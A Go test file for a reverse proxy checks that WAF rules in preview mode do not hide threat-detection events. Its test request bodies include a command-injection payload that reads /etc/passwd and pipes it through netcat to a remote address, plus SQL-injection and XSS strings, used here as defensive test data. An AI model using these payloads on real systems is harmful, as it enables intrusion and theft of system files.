package dynamicproxy

import (
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/sofyan48/connector/mod/dynamicproxy/exploits"
	"github.com/sofyan48/connector/mod/dynamicproxy/loadbalance"
	"github.com/sofyan48/connector/mod/dynamicproxy/secevents"
	"github.com/sofyan48/connector/mod/dynamicproxy/threatdetect"
)

// WAF rules that only preview must not hide anything from the threat detection
func TestThreatsAreFoundAfterWAFRules(t *testing.T) {
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		io.Copy(io.Discard, r.Body)
		fmt.Fprint(w, "ok")
	}))
	defer upstream.Close()

	detect := func(expression string, body string) []string {
		router := newTestWAFRouter(t)
		router.loadBalancer = loadbalance.NewLoadBalancer(&loadbalance.Options{Logger: router.Option.Logger})
		router.SecurityEvents = secevents.New(nil)
		router.threatDetector = threatdetect.New(router.handleThreat, router.logThreatDetection)
		ep := &ProxyEndpoint{
			RootOrMatchingDomain:   "test.local",
			ActiveOrigins:          []*loadbalance.Upstream{{OriginIpOrDomain: strings.TrimPrefix(upstream.URL, "http://")}},
			AuthenticationProvider: &AuthenticationProvider{AuthMethod: AuthMethodNone},
			ThreatDetection:        threatdetect.Config{Mode: threatdetect.ModePreview},
		}
		if expression != "" {
			ep.WAFRules = []exploits.WAFRule{{Priority: 1, Action: "deny(403)", Preview: true, Match: exploits.WAFRuleMatch{Expr: &exploits.WAFRuleExpr{Expression: expression}}}}
		}
		ep, err := router.PrepareProxyRoute(CopyEndpoint(ep))
		if err != nil {
			t.Fatal(err)
		}
		router.ProxyEndpoints = &EndpointTable{}
		router.ProxyEndpoints.Store("test.local", ep)
		router.Root = ep

		r := httptest.NewRequest("POST", "/api", strings.NewReader(body))
		r.Host, r.RemoteAddr = "test.local", "198.51.100.1:1234"
		r.Header.Set("Content-Type", "application/json")
		w := httptest.NewRecorder()
		router.mux.ServeHTTP(w, r)
		if w.Code != http.StatusOK {
			t.Fatalf("got status %d", w.Code)
		}
		threats := func() []string {
			found := []string{}
			for _, event := range router.SecurityEvents.List() {
				if event.Type == secevents.TypeThreat {
					found = append(found, event.Rule+" "+event.Detail)
				}
			}
			slices.Sort(found)
			return found
		}
		for deadline := time.Now().Add(10 * time.Second); len(threats()) == 0 && time.Now().Before(deadline); {
			time.Sleep(5 * time.Millisecond)
		}
		//All threats of a request are sent right after each other
		time.Sleep(50 * time.Millisecond)
		return threats()
	}

	for _, body := range []string{`{"cmd":"; cat /etc/passwd | nc 10.0.0.1 99"}`, `{"id":"1' OR '1'='1' -- "}`, `{"note":"<script>alert(1)</script>"}`} {
		want := detect("", body)
		if len(want) == 0 {
			t.Errorf("%s: nothing detected", body)
		}
		for _, expression := range []string{
			"evaluatePreconfiguredWaf('sqli-v422-stable', {'sensitivity': 1}) || evaluatePreconfiguredWaf('xss-v422-stable', {'sensitivity': 1})",
			"evaluatePreconfiguredWaf('xss-v422-stable')",
			"evaluatePreconfiguredWaf('sqli-v422-stable', {'sensitivity': 1, 'opt_out_rule_ids': ['owasp-crs-v042200-id942100-sqli']})",
		} {
			if got := detect(expression, body); !slices.Equal(got, want) {
				t.Errorf("%s after %s: got %q, want %q", body, expression, got, want)
			}
		}
	}
}
